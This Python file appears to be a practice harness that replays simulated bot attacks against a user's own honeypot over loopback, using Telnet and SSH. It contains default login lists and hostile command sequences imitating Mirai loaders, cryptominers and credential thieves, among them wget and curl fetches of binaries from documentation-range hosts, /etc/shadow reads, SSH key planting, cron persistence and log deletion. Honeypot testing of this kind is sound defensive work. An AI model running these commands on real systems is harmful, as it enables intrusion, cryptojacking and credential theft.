"""Practice attacks against your own trap. They imitate well-known bot behaviour; they are not recordings of real attackers.

Every attacker gets its own loopback address (127.0.1.x), so the trap sees different visitors.
"""
import asyncio
import re

import asyncssh

IAC = 255
LOGINS = [("root", "123456"), ("root", "admin"), ("admin", "admin"), ("root", "root"), ("root", "password"), ("root", "qwerty")]
SCRIPTS = {  # addresses of the documentation ranges, nothing answers there
    "mirai": ("127.0.1.11", ["enable", "system", "shell", "sh", "/bin/busybox ECCHI", "cat /proc/mounts; /bin/busybox ECCHI", "cd /tmp || cd /var/run", "echo -e '\\x6b\\x61\\x6d\\x69'",
                             "wget http://203.0.113.7/bins/mips -O .x; chmod 777 .x; ./.x telnet.mips", "wget http://203.0.113.7/bins/x86 -O .x; chmod 777 .x; ./.x telnet.x86", "rm -rf .x", "exit"]),
    "mirai again": ("127.0.1.12", ["enable", "system", "shell", "sh", "/bin/busybox KURA", "cat /proc/mounts; /bin/busybox KURA", "cd /tmp || cd /var/run", "echo -e '\\x6b\\x61\\x6d\\x69'",
                                   "wget http://198.51.100.20/bins/mips -O .x; chmod 777 .x; ./.x telnet.mips", "wget http://198.51.100.20/bins/x86 -O .x; chmod 777 .x; ./.x telnet.x86", "rm -rf .x", "exit"]),
    "miner": ("127.0.1.21", ["uname -a", "nproc; cat /proc/cpuinfo | grep name | wc -l", "free -m", "pkill xmrig", "cd /var/tmp && curl -s -o kworker http://203.0.113.50/xmrig.tar.gz && chmod +x kworker",
                             "./kworker -o stratum+tcp://pool.example.net:3333 -u wallet --donate-level 1", "(crontab -l; echo '*/5 * * * * /var/tmp/kworker') | crontab -", "echo '*/5 * * * * /var/tmp/kworker' | crontab -", "crontab -l", "history -c", "exit"]),
    "thief": ("127.0.1.31", ["whoami", "w", "ls -la /root", "cat /root/.bash_history", "cat /opt/payments/.env", "cat /opt/payments/backup.sh", "cat /etc/shadow | head -3", "ls -la /var/backups", "exit"]),
    "key planter": ("127.0.1.41", ["id", "mkdir -p ~/.ssh && echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB practice' >> ~/.ssh/authorized_keys", "chmod 600 ~/.ssh/authorized_keys", "iptables -F", "rm -rf /var/log/auth.log", "exit"]),
    "curious": ("127.0.1.51", ["docker ps", "find / -name '*.pem' 2>/dev/null", "systemctl status nginx", "python3 --version", "ls /opt/payments", "ssh backup@10.20.0.30", "exit"]),
    "knocker": ("127.0.1.61", None),
}
SSH = {  # one command per connection, as most SSH bots do it
    "ssh miner": ("127.0.1.81", ["uname -s -v -n -r -m", "nproc", "cd /tmp && wget -q http://203.0.113.50/c3pool.sh && bash c3pool.sh --donate-level 1", "echo 'root:Xk29' | chpasswd"]),
    "ssh keys": ("127.0.1.82", ["cd ~ && rm -rf .ssh && mkdir .ssh && echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAB practice' >> .ssh/authorized_keys && chmod -R go= ~/.ssh", "cat /proc/cpuinfo | grep name | wc -l", "ls -lh $(which ls)", "crontab -l", "w", "uname -m"]),
}


async def attack(port, address, script, logins=LOGINS, pause=0.0):
    """Log in and run the lines. Returns everything the attacker saw."""
    reader, writer = await asyncio.open_connection("127.0.0.1", port, local_addr=(address, 0))
    seen = ""

    async def until(pattern):
        nonlocal seen
        part = ""
        while not re.search(pattern, part):
            data = await asyncio.wait_for(reader.read(4096), 30)
            if not data:
                break
            part += re.sub(rb"\xff[\xfb-\xfe].", b"", data).decode("utf-8", "replace")
        seen += part
        return part

    try:
        await until("login: $")
        inside = False
        for user, password in logins if script else logins[:1]:
            writer.write(f"{user}\r\n".encode())
            await until("Password: $")
            writer.write(f"{password}\r\n".encode())
            if inside := bool(re.search(r"[#$] $", await until(r"[#$] $|login: $"))):
                break
        for line in script or [] if inside else []:
            await asyncio.sleep(pause)
            writer.write(f"{line}\r\n".encode())
            await until(r"@[\w-]+:\S*[#$] $")
    finally:
        writer.close()
    return seen


async def attack_ssh(port, address, script, logins=LOGINS):
    for user, password in logins:
        try:
            async with asyncssh.connect("127.0.0.1", port, local_addr=(address, 0), username=user, password=password, known_hosts=None, client_keys=None, agent_path=None, config=None) as c:
                return "".join([(await c.run(line)).stdout for line in script])
        except asyncssh.PermissionDenied:
            continue
    return ""


async def everyone(port, ssh_port):
    names = [*SCRIPTS, *SSH]
    screens = dict(zip(names, await asyncio.gather(*(attack(port, *v) for v in SCRIPTS.values()), *(attack_ssh(ssh_port, *v) for v in SSH.values()))))
    if stolen := re.search(r"sshpass -p '([^']+)'", screens["thief"]):  # the thief sells the password, somebody else tries it
        screens["buyer"] = await attack(port, "127.0.1.71", ["id", "ls -la", "exit"], [("backup", stolen[1])])
    return screens
